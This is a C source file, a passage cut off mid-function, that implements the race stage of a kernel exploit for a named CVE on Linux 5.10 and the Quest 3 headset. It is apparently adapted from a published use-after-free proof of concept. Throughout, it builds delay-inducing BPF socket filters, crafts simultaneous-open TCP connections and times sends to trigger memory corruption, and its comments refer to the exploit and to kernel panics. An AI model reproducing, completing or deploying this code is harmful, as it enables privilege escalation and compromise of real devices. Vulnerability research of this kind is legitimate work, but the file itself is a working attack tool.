/*
 * Minimal CVE-2026-143204 race harness for Linux 5.10 / Quest 3.
 * Adapted from Hyunwoo Kim's Use-After-Rebirth Ubuntu PoC (race stage only).
 * Goal: reproduce the listener->connected conversion race and the
 * deferred-accept child that purges a shallow-copied out-of-order tree.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/resource.h>
#include <sys/sendfile.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

#ifndef SO_MEMINFO
#define SO_MEMINFO 55
#endif
#ifndef SK_MEMINFO_VARS
#define SK_MEMINFO_RMEM_ALLOC 0
#define SK_MEMINFO_BACKLOG 7
#define SK_MEMINFO_VARS 9
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 61
#endif

#define NL_SCANS 455U
#define P_PAYLOAD 224U
#define LOST_LEN 96U
#define OOO_LEN 64U
#define BASE_PORT 20000U
#define PORT_GAP 4096U
#define MAX_ATTEMPTS 64U
#define CONNECT_TIMEOUT_MS 500
#define BARRIER_TIMEOUT_MS 2000
#define RETAIN_TIMEOUT_MS 65000
#define RACE_DELAY_US 8
#define LEAD_NS 10000ULL

static unsigned int race_delay_us = RACE_DELAY_US;
static uint64_t lead_ns = LEAD_NS;
static unsigned int hot_n = NL_SCANS;
static unsigned int hot_mode;	/* 0 = PAY_OFFSET, 1 = indirect loads */
static unsigned int p_payload = P_PAYLOAD;
static unsigned int old_presleep_us;
static int diag;
static int sf_mode;		/* send P with sendfile() instead of send() */
static int sf_fd = -1;		/* page-cache source for sendfile() */
static unsigned int hop_opts_len;	/* IPv6 ext header bytes on P */
static unsigned int rp_hot_n;		/* reuseport-stage hot loop count */
static int self_lane;		/* connect the victim to its own port for V */
static int q_listen;		/* q lane is a real listener; accept then send L/V */
static int lane_prestart;	/* start lane connect before the morph returns */
static unsigned int prestart_delay_us;
static int fast_lane;		/* morph thread drives vfd's connect itself */

/* Controlled preemption of the old thread.  The filter runs with
 * migrate_disable() == preempt_disable(), so a spinner woken while the
 * old thread is inside tcp_filter() cannot run until the filter returns.
 * preempt_enable() then reschedules to the spinner before tcp_check_req()
 * clones the parent, holding the clone back until the q lane has queued
 * V.  spin_hold_us == 0 disables this. */
static unsigned int spin_hold_us;
/* Opt-in via BINGSU_EARLY_RETRY=<us>: retry the pre-connect L/V sends on
 * EAGAIN until the simultaneous open reaches ESTABLISHED, instead of waiting
 * for connect_until() and paying a second, later send. */
static unsigned int early_retry_us;
static atomic_int spin_release;	/* q lane queued V (or aborted) */
static uint64_t spin_wake_ns;

struct spin_arg {
	int cpu;
	int fd;			/* pipe read end; morph writes one byte */
	unsigned int hold_us;
	atomic_int ready, done;
	uint64_t t_wake, t_start, t_end;
	int err;
};

static uint64_t global_deadline_ns;
static volatile sig_atomic_t interrupted;
static volatile sig_atomic_t trigger_requested;
static unsigned int port_base = 20000U;

/* When nonzero, the hot filter starts with a small rule that drops a
 * SYN-without-ACK whose source port is this value.  That lets the
 * listener keep the real delay filter attached from the start while q's
 * prestage SYN is still discarded, eliminating the second filter that
 * would otherwise exceed sk_omem_alloc (optmem_max = 20480). */
static unsigned int drop_syn_sport;

struct old_arg {
	atomic_int ready, go, cancel, armed, sending, done, error;
	uint16_t port;
	int cpu;
	int fd;
	uint64_t send_ns;
	uint64_t t_send0, t_send1;
	uint64_t freq_after;
	unsigned int send_retries;
};

struct lane {
	atomic_int ready, go, cancel, done;
	struct sockaddr_in6 destination;
	struct old_arg *old;
	uint64_t start_ns, deadline_ns;
	int fd, cpu;
	int child_fd;
	bool sender;
	bool listen;
	bool l_done, v_done, l_before_v;
	bool peer_inflight_at_v, peer_inflight_sampled;
	bool pre_data;		/* L/V were queued before the lane started */
	int first_connect_errno, final_error;
	int early_errno;	/* errno from the pre-connect V send */
	unsigned int early_state;	/* q socket TCP state after that send */
	ssize_t early_l, early_v, late_l, late_v;
	bool v_early;
	uint64_t t_go_exit, t_conn0, t_conn1, t_v0, t_v1, t_v_done, t_est;
	uint64_t t_late0, t_late1, t_lv0;
	uint64_t t_extra0, t_extra1;
	ssize_t extra_n;
};

struct round_result {
	int victim_fd, q_fd, old_fd;
	unsigned int attempt;
	unsigned int ooo, ooo_after;
	uint64_t morph_ns, morph_delta_ns;
	uint64_t rmem_clear_us;
	uint64_t err_wake_ns;	/* absolute time poll(old_fd) woke on RST */
	uint64_t err_poll_ns;	/* absolute time the poll started */
	int err_events;
};

static uint64_t mono_ns(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

/*
 * Durable progress markers. A kernel panic must not eat the only record of
 * how far the exploit got, so every marker is written and fsync'd.
 */
static int mark_fd = -1;
static int mem_diag;

/* /proc/buddyinfo is SELinux-denied, but /proc/vmstat is readable.  */
static int read_vmstat(unsigned long *free_pages, unsigned long *slab_u,
		       unsigned long *slab_r)
{
	FILE *file = fopen("/proc/vmstat", "r");
	char line[128];
	unsigned long value;

	if (!file)
		return -1;
	while (fgets(line, sizeof(line), file)) {
		if (sscanf(line, "nr_free_pages %lu", &value) == 1)
			*free_pages = value;
		else if (sscanf(line, "nr_slab_unreclaimable %lu", &value) == 1)
			*slab_u = value;
		else if (sscanf(line, "nr_slab_reclaimable %lu", &value) == 1)
			*slab_r = value;
	}
	fclose(file);
	return 0;
}

static unsigned long order0_free_pages(void)
{
	unsigned long free_pages = 0, slab_u = 0, slab_r = 0;

	if (read_vmstat(&free_pages, &slab_u, &slab_r) != 0)
		return 0;
	return free_pages;
}

static unsigned long sample_free(void)
{
	return mem_diag ? order0_free_pages() : 0;
}

static void mark(const char *format, ...)
{
	char buffer[320];
	va_list arguments;
	int length;

	length = snprintf(buffer, sizeof(buffer), "T=%llu ",
			  (unsigned long long)(mono_ns() / 1000ULL));
	va_start(arguments, format);
	length += vsnprintf(buffer + length, sizeof(buffer) - (size_t)length,
			    format, arguments);
	va_end(arguments);
	if (length > (int)sizeof(buffer) - 2)
		length = (int)sizeof(buffer) - 2;
	buffer[length++] = '\n';
	if (mark_fd >= 0) {
		ssize_t ignored = write(mark_fd, buffer, (size_t)length);
		(void)ignored;
		fsync(mark_fd);
	}
	(void)fwrite(buffer, 1, (size_t)length, stderr);
	fflush(stderr);
}

static void mem_mark(const char *stage)
{
	unsigned long free_pages = 0, slab_u = 0, slab_r = 0;

	if (!mem_diag)
		return;
	if (read_vmstat(&free_pages, &slab_u, &slab_r) != 0)
		return;
	mark("MEM %s free=%lu slabU=%lu slabR=%lu", stage, free_pages,
	     slab_u, slab_r);
}

static uint64_t deadline_ms(unsigned int ms)
{
	uint64_t d = mono_ns() + (uint64_t)ms * 1000000ULL;
	return d < global_deadline_ns ? d : global_deadline_ns;
}

static bool stopping(void)
{
	return interrupted || mono_ns() >= global_deadline_ns;
}

static void on_signal(int sig)
{
	if (sig == SIGUSR1)
		trigger_requested = 1;
	else
		interrupted = 1;
}

static void install_signals(void)
{
	struct sigaction sa;
	memset(&sa, 0, sizeof sa);
	sa.sa_handler = on_signal;
	sigemptyset(&sa.sa_mask);
	sigaction(SIGALRM, &sa, NULL);
	sigaction(SIGINT, &sa, NULL);
	sigaction(SIGTERM, &sa, NULL);
	sigaction(SIGUSR1, &sa, NULL);
	sa.sa_handler = SIG_IGN;
	sigaction(SIGPIPE, &sa, NULL);
}

static inline void relax_cpu(void)
{
	atomic_signal_fence(memory_order_seq_cst);
}

static void busy_wait_us(unsigned int us)
{
	uint64_t end = mono_ns() + (uint64_t)us * 1000ULL;
	while (mono_ns() < end)
		relax_cpu();
}

static int pin_cpu(int cpu)
{
	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof set, &set) != 0)
		return errno;
	return 0;
}

static struct sock_filter ins(uint16_t code, uint8_t jt, uint8_t jf, uint32_t k)
{
	struct sock_filter i = { .code = code, .jt = jt, .jf = jf, .k = k };
	return i;
}

static unsigned int filter_len;
static unsigned int old_mss;
static unsigned int q_skew_ns;
static int drop_p;
static int prestage_q;
static int prestage_data;	/* queue L/V on q during the prestage */
static unsigned int prestage_settle_us = 500U;
static int spy_v;		/* timestamp V arrival/purge on the parent */
static int spy_cpu = 1;
static int spy_ooo;		/* also sample TCP_INFO (takes sk_lock!) */
static int extra_v;		/* time one extra V send after the race sends */

/* Temporary listener filter used only while q's initial SYN is sent:
 * drop pure SYNs (flags & 0x12 == 0x02) so no request sock is created
 * in the victim's ehash, but pass everything else. */
static const struct sock_filter drop_syn_prog[] = {
	{ .code = BPF_LD | BPF_B | BPF_ABS, .jt = 0, .jf = 0, .k = 13 },
	{ .code = BPF_ALU | BPF_AND | BPF_K, .jt = 0, .jf = 0, .k = 0x12 },
	{ .code = BPF_JMP | BPF_JEQ | BPF_K, .jt = 0, .jf = 1, .k = 0x02 },
	{ .code = BPF_RET | BPF_K, .jt = 0, .jf = 0, .k = 0 },
	{ .code = BPF_RET | BPF_K, .jt = 0, .jf = 0, .k = UINT32_MAX },
};
static const unsigned int drop_syn_len =
	sizeof(drop_syn_prog) / sizeof(drop_syn_prog[0]);

static struct sock_filter *build_filter(void)
{
	struct sock_filter *p = calloc(64 + hot_n * 2, sizeof *p);
	size_t idx = 0, jump_over, classifier;
	unsigned int i;

	if (!p)
		return NULL;
	if (drop_syn_sport) {
		size_t ja[3];
		unsigned int hi = (drop_syn_sport >> 8) & 0xff;
		unsigned int lo = drop_syn_sport & 0xff;

		/* Packets from q's port skip the delay loop but still run
		 * the payload classifier:
		 *  - bare SYN: dropped, keeping q in SYN_SENT during the
		 *    prestage;
		 *  - SYN+ACK: accepted immediately, so the crossed
		 *    handshake itself is not delayed by the filter that is
		 *    supposed to delay only the old flow;
		 *  - data: falls into the payload classifier, where L is
		 *    dropped and V is accepted.  That preserves the
		 *    sequence gap that makes V out-of-order on the victim.
		 * Any other source port runs the full delay program. */
		p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, 0);
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, hi);
		p[idx++] = ins(BPF_JMP | BPF_JA, 0, 0, 0);
		ja[0] = idx - 1;
		p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, 1);
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, lo);
		p[idx++] = ins(BPF_JMP | BPF_JA, 0, 0, 0);
		ja[1] = idx - 1;
		p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, 13);
		p[idx++] = ins(BPF_ALU | BPF_AND | BPF_K, 0, 0, 0x12);
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, 0x02);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 0x12);
		p[idx++] = ins(BPF_JMP | BPF_JA, 0, 0, 0);
		ja[2] = idx - 1;
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
		for (i = 0; i < 3; i++)
			p[ja[i]].k = (uint32_t)(idx - (ja[i] + 1));
	}
	/* Diagnostic modes 14/15: drop when the byte at the computed
	 * offset (14: TCP doff*4, 15: fixed 32) is 0xA5.  Locates the
	 * payload relative to the classic filter's skb->data view. */
	if (hot_mode == 14 || hot_mode == 15) {
		if (hot_mode == 14) {
			p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
			p[idx++] = ins(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
			p[idx++] = ins(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
			p[idx++] = ins(BPF_MISC | BPF_TAX, 0, 0, 0);
			p[idx++] = ins(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
			p[idx++] = ins(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
			p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
			p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
		} else {
			p[idx++] = ins(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
			p[idx++] = ins(BPF_JMP | BPF_JGT | BPF_K, 1, 0, 32);
			p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
			p[idx++] = ins(BPF_LDX | BPF_IMM, 0, 0, 32);
			p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
		}
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 0xA5);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
		filter_len = (unsigned int)idx;
		return p;
	}
	/* Diagnostic mode 13: read the byte at fixed offset K (lead_ns)
	 * and drop the packet when it is 0xA5.  Used to locate the TCP
	 * payload relative to skb->data. */
	if (hot_mode == 13) {
		unsigned int k = (unsigned int)lead_ns;
		p[idx++] = ins(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
		p[idx++] = ins(BPF_JMP | BPF_JGT | BPF_K, 1, 0, k);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
		p[idx++] = ins(BPF_LDX | BPF_IMM, 0, 0, k);
		p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 0xA5);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
		filter_len = (unsigned int)idx;
		return p;
	}
	p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
	p[idx++] = ins(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
	p[idx++] = ins(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
	p[idx++] = ins(BPF_MISC | BPF_TAX, 0, 0, 0);
	p[idx++] = ins(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
	p[idx++] = ins(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	/* NLATTR mode encodes the whole payload length in the first
	 * netlink attribute, so use its low byte as the payload tag. */
	p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0,
		       hot_mode == 5 ? (p_payload & 0xff) :
		       hot_mode == 10 ? 8 : 'P');
	jump_over = idx++;
	if (hot_mode == 0) {
		/* Pure skb_get_poff calls: one helper per instruction. */
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
				       (uint32_t)(SKF_AD_OFF + SKF_AD_PAY_OFFSET));
	} else if (hot_mode == 2 || hot_mode == 3) {
		/* Division/modulo: 1 eBPF insn each, so ~4x more fit. */
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_ALU |
				       (hot_mode == 2 ? BPF_MOD : BPF_DIV) |
				       BPF_K, 0, 0, 0xFFFFFFFBU);
	} else if (hot_mode == 4) {
		/* Control: same instruction count, essentially free. */
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_ALU | BPF_ADD | BPF_K, 0, 0, 0);
	} else if (hot_mode == 5) {
		/* Netlink attribute scan: each helper walks the whole
		 * linear payload (nla_find), so cost scales with P's
		 * length.  The payload is a chain of 4-byte attributes of
		 * type 1 whose first length is 'P' (0x50), and P is kept
		 * under the ~384-byte linear area so skb_is_nonlinear()
		 * stays false.  X already holds doff*4 from the
		 * classifier, so TXA restores the payload start and X
		 * doubles as a search type that never matches: every call
		 * walks the entire payload. */
		for (i = 0; i < hot_n; i++) {
			p[idx++] = ins(BPF_MISC | BPF_TXA, 0, 0, 0);
			/* SKF_AD_NLATTR scans only top-level attributes,
			 * so it just steps over our outer header.  The
			 * nested variant enters nla_find_nested() and walks
			 * every 4-byte child, which is what makes the cost
			 * scale with the payload length. */
			p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
				       (uint32_t)(SKF_AD_OFF + SKF_AD_NLATTR_NEST));
		}
	} else if (hot_mode == 7) {
		/* bpf_user_rnd_u32: per-CPU prandom state plus
		 * get_cpu_var/put_cpu_var, heavier per eBPF insn than the
		 * skb helpers.  Same 4-insn conversion as PAY_OFFSET. */
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
				       (uint32_t)(SKF_AD_OFF + SKF_AD_RANDOM));
	} else if (hot_mode == 8) {
		/* In-bounds deep loads.  A classic load past skb->len
		 * exits the converted eBPF program with 0 (drop), which
		 * silently ate P's data segment when the fixed
		 * plen-64 index exceeded the real skb length.  Anchor X
		 * to the end of every skb instead: X = len - 32.  Only
		 * P-tagged payloads reach this loop. */
		p[idx++] = ins(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
		p[idx++] = ins(BPF_ALU | BPF_SUB | BPF_K, 0, 0, 32);
		p[idx++] = ins(BPF_MISC | BPF_TAX, 0, 0, 0);
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	} else if (hot_mode == 9 || hot_mode == 10) {
		/* Linearity / netlink-parse detector.  A = payload offset,
		 * X = 1, and the filler places a type-1 child at payload+4.
		 * If the skb is linear and the outer nla_len check passes,
		 * the helper finds it and A becomes nonzero.  Drop the
		 * packet when A == 0 so accept() success is the signal. */
		p[idx++] = ins(BPF_MISC | BPF_TXA, 0, 0, 0);
		p[idx++] = ins(BPF_LDX | BPF_IMM, 0, 0, 1);
		p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
			       (uint32_t)(SKF_AD_OFF + SKF_AD_NLATTR_NEST));
		p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 0);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
		p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
	} else if (hot_mode == 16) {
		/* Fixed deep byte loads.  Cheap to convert (one eBPF insn
		 * each) but every execution lands past the linear head when
		 * the payload came from sendfile(), so bpf_skb_load_helper_1
		 * calls skb_copy_bits() through the fragment list.  That
		 * buys delay per conversion byte instead of per cBPF insn. */
		unsigned int off = p_payload > 128 ? p_payload - 32 : 64;

		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_LD | BPF_B | BPF_ABS, 0, 0, off);
	} else {
		/* Indirect byte loads far into the fragmented payload. */
		p[idx++] = ins(BPF_LDX | BPF_IMM, 0, 0,
			       p_payload > 1024 ? p_payload - 64 : p_payload - 16);
		for (i = 0; i < hot_n; i++)
			p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	}
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, drop_p ? 0 : UINT32_MAX);
	classifier = idx;
	p[jump_over] = ins(BPF_JMP | BPF_JA, 0, 0,
			   (uint32_t)(classifier - jump_over - 1));
	p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, 'L');
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	filter_len = (unsigned int)idx;
	return p;
}

static int attach_filter_len(int fd, const struct sock_filter *f,
			     unsigned int len)
{
	struct sock_fprog prog = { .len = (unsigned short)len,
				   .filter = (void *)f };
	if (setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog, sizeof prog) != 0)
		return errno;
	return 0;
}

/*
 * Optional second filter stage attached to the reuseport group.  It runs
 * in reuseport_select_sock() before the listener's own socket filter and
 * has its own optmem budget.  The skb still has its IPv6 header at
 * skb->data, so locate the payload with SKF_AD_PAY_OFFSET instead of the
 * fixed TCP-header offsets used by the socket-stage filter.  Return 0 so
 * the single-socket group always selects the victim listener.
 */
static struct sock_filter *build_reuseport_filter(unsigned int *out_len)
{
	struct sock_filter *p = calloc(64 + rp_hot_n, sizeof *p);
	size_t idx = 0;
	unsigned int i;

	if (!p)
		return NULL;
	p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
		       (uint32_t)(SKF_AD_OFF + SKF_AD_PAY_OFFSET));
	p[idx++] = ins(BPF_MISC | BPF_TAX, 0, 0, 0);
	p[idx++] = ins(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	p[idx++] = ins(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 'P');
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
	for (i = 0; i < rp_hot_n; i++)
		p[idx++] = ins(BPF_LD | BPF_W | BPF_ABS, 0, 0,
			       (uint32_t)(SKF_AD_OFF + SKF_AD_PAY_OFFSET));
	p[idx++] = ins(BPF_RET | BPF_K, 0, 0, 0);
	*out_len = (unsigned int)idx;
	return p;
}

static int attach_reuseport_filter(int fd)
{
	struct sock_filter *rp;
	struct sock_fprog prog;
	unsigned int len;
	int err;

	if (!rp_hot_n)
		return 0;
	rp = build_reuseport_filter(&len);
	if (!rp)
		return ENOMEM;
	prog.len = (unsigned short)len;
	prog.filter = (void *)rp;
	err = setsockopt(fd, SOL_SOCKET, SO_ATTACH_REUSEPORT_CBPF,
			 &prog, sizeof prog) ? errno : 0;
	free(rp);
	return err;
}

static int attach_filter(int fd, const struct sock_filter *f)
{
	return attach_filter_len(fd, f, filter_len);
}

static int set_opt(int fd, int level, int opt, int val)
{
	if (setsockopt(fd, level, opt, &val, sizeof val) != 0)
		return errno;
	return 0;
}

static int connect_until(int fd, const struct sockaddr *sa, socklen_t len,
			 uint64_t deadline)
{
	unsigned int fast = 0;
	for (;;) {
		int r = connect(fd, sa, len);
		if (r == 0 || (r < 0 && errno == EISCONN))
			return 0;
		if (r < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (stopping() || mono_ns() >= deadline)
			return ETIMEDOUT;
		if (++fast >= 2)
			break;
		relax_cpu();
	}
	for (;;) {
		struct pollfd pfd = { .fd = fd, .events = POLLOUT };
		uint64_t now = mono_ns();
		int timeout, r, err = 0;
		socklen_t elen = sizeof err;
		if (stopping() || now >= deadline)
			return ETIMEDOUT;
		timeout = (int)((deadline - now + 999999ULL) / 1000000ULL);
		if (timeout < 1)
			timeout = 1;
		r = poll(&pfd, 1, timeout);
		if (r < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (r == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &elen) != 0)
			return errno;
		return err;
	}
}

static int send_once(int fd, const void *data, size_t len)
{
	ssize_t n = send(fd, data, len, MSG_DONTWAIT | MSG_NOSIGNAL);
	if (n == (ssize_t)len)
		return 0;
	return n < 0 ? errno : EIO;
}

/*
 * Send P with IPv6 Hop-by-Hop and Destination Options headers.  The
 * classic PAY_OFFSET helper re-parses the extension header chain on
 * every hot instruction, so this multiplies the filter cost without
 * spending any of the optmem_max instruction budget.  The options are
 * pure Pad1 bytes, so every hop ignores them.
 */
static ssize_t send_with_extopts(int fd, const void *data, size_t len)
{
	unsigned char cbuf[CMSG_SPACE(2048) * 2];
	unsigned char *h;
	unsigned int hlen = hop_opts_len;
	struct iovec iov = { .iov_base = (void *)data, .iov_len = len };
	struct msghdr msg;
	struct cmsghdr *cm;
	ssize_t n;

	if (hlen < 8)
		hlen = 8;
	hlen &= ~7U;
	if (hlen > 2048)
		hlen = 2048;
	memset(cbuf, 0, sizeof cbuf);
	memset(&msg, 0, sizeof msg);
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;
	msg.msg_control = cbuf;
	msg.msg_controllen = CMSG_SPACE(hlen) * 2;
	cm = CMSG_FIRSTHDR(&msg);
	cm->cmsg_level = IPPROTO_IPV6;
	cm->cmsg_type = IPV6_HOPOPTS;
	cm->cmsg_len = CMSG_LEN(hlen);
	h = CMSG_DATA(cm);
	h[0] = IPPROTO_DSTOPTS;
	h[1] = (unsigned char)(hlen / 8 - 1);
	/* everything else stays Pad1 (zero) */
	cm = CMSG_NXTHDR(&msg, cm);
	cm->cmsg_level = IPPROTO_IPV6;
	cm->cmsg_type = IPV6_DSTOPTS;
	cm->cmsg_len = CMSG_LEN(hlen);
	h = CMSG_DATA(cm);
	h[0] = IPPROTO_TCP;
	h[1] = (unsigned char)(hlen / 8 - 1);
	n = sendmsg(fd, &msg, MSG_DONTWAIT | MSG_NOSIGNAL);
	return n;
}

static int make_victim(const struct sock_filter *f, unsigned int flen,
		       uint16_t port, struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 a;
	socklen_t alen = sizeof *bound;
	int fd, one = 1, zero = 0, tmo = RETAIN_TIMEOUT_MS, err;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	err = set_opt(fd, SOL_SOCKET, SO_REUSEADDR, one);
	if (!err && rp_hot_n)
		err = set_opt(fd, SOL_SOCKET, SO_REUSEPORT, one);
	if (!err) err = set_opt(fd, IPPROTO_IPV6, IPV6_V6ONLY, zero);
	if (!err) err = set_opt(fd, IPPROTO_TCP, TCP_NODELAY, one);
	if (!err) err = set_opt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, one);
	if (!err) err = set_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, tmo);
	if (err)
		goto fail;
	memset(&a, 0, sizeof a);
	a.sin6_family = AF_INET6;
	a.sin6_port = htons(port);
	a.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&a, sizeof a) != 0) {
		err = errno; fprintf(stderr, "make_victim: bind %d\n", err);
		goto fail;
	}
	if (listen(fd, 16) != 0) {
		err = errno; fprintf(stderr, "make_victim: listen %d\n", err);
		goto fail;
	}
	if (rp_hot_n) {
		err = attach_reuseport_filter(fd);
		if (err) {
			fprintf(stderr, "make_victim: reuseport attach %d\n", err);
			goto fail;
		}
	}
	if (attach_filter_len(fd, f, flen) != 0) {
		err = errno; fprintf(stderr, "make_victim: attach %d\n", err);
		goto fail;
	}
	if (getsockname(fd, (struct sockaddr *)bound, &alen) != 0) {
		err = errno; fprintf(stderr, "make_victim: getsockname %d\n", err);
		goto fail;
	}
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -err;
}

static int make_q(uint16_t port, struct sockaddr_in6 *bound)
{
	socklen_t alen = sizeof *bound;
	int fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	int one = 1, tmo = RETAIN_TIMEOUT_MS;
	if (fd < 0)
		return -errno;
	if (set_opt(fd, SOL_SOCKET, SO_REUSEADDR, one) ||
	    set_opt(fd, IPPROTO_TCP, TCP_NODELAY, one) ||
	    set_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, tmo)) {
		int e = errno;
		close(fd);
		return -e;
	}
	memset(bound, 0, sizeof *bound);
	bound->sin6_family = AF_INET6;
	bound->sin6_port = htons(port);
	bound->sin6_addr = in6addr_loopback;
	/* Bound but NOT listening: the Q lane connects this socket to the
	 * victim's old port, forming a TCP simultaneous open.  Listening
	 * here would turn the peer into a server child and require accept()
	 * before any L/V byte could be queued. */
	if (bind(fd, (struct sockaddr *)bound, sizeof *bound) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound, &alen) != 0) {
		int e = errno;
		close(fd);
		return -e;
	}
	if (q_listen && listen(fd, 16) != 0) {
		int e = errno;
		close(fd);
		return -e;
	}
	return fd;
}

static int read_ooo(int fd, unsigned int *v)
{
	struct tcp_info ti;
	socklen_t len = sizeof ti;
	memset(&ti, 0, sizeof ti);
	if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &ti, &len) != 0)
		return errno;
	*v = ti.tcpi_rcv_ooopack;
	return 0;
}

static int read_state_ooo(int fd, unsigned int *state, unsigned int *v)
{
	struct tcp_info ti;
	socklen_t len = sizeof ti;
	memset(&ti, 0, sizeof ti);
	if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &ti, &len) != 0)
		return errno;
	*state = ti.tcpi_state;
	*v = ti.tcpi_rcv_ooopack;
	return 0;
}

static int read_full(int fd, unsigned int *state, unsigned int *ooo,
		     unsigned long long *acked, unsigned long long *unacked)
{
	struct tcp_info ti;
	socklen_t len = sizeof ti;
	memset(&ti, 0, sizeof ti);
	if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &ti, &len) != 0)
		return errno;
	*state = ti.tcpi_state;
	*ooo = ti.tcpi_rcv_ooopack;
	*acked = ti.tcpi_bytes_acked;
	*unacked = ti.tcpi_unacked;
	return 0;
}

static int read_mem(int fd, unsigned int *rmem, unsigned int *backlog)
{
	uint32_t info[SK_MEMINFO_VARS];
	socklen_t len = sizeof info;
	memset(info, 0, sizeof info);
	if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, info, &len) != 0)
		return errno;
	if (len < (SK_MEMINFO_BACKLOG + 1) * sizeof info[0])
		return EPROTO;
